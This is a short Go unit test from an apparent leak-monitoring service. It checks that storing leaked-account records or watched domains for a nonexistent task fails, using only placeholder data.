func TestLeakRowsRequireAnExistingTask(t *testing.T) {
	_, pg, _ := leakradarTestServer(t, func(http.ResponseWriter, *http.Request) {})
	store := db.NewLeakedAccountStore(pg)
	const ghost = int64(987654321)
	if _, err := store.UpsertLeakedAccounts(context.Background(), ghost, ghost, []db.LeakedAccountInput{{
		Domain: "example.com", Email: "a@example.com", LeakType: db.LeakTypeEmployees,
	}}); err == nil {
		t.Error("a leaked account was stored for a task that does not exist")
	}
	if err := store.WatchLeakDomain(context.Background(), ghost, ghost, "example.com", "goal"); err == nil {
		t.Error("a watched domain was stored for a task that does not exist")
	}
}
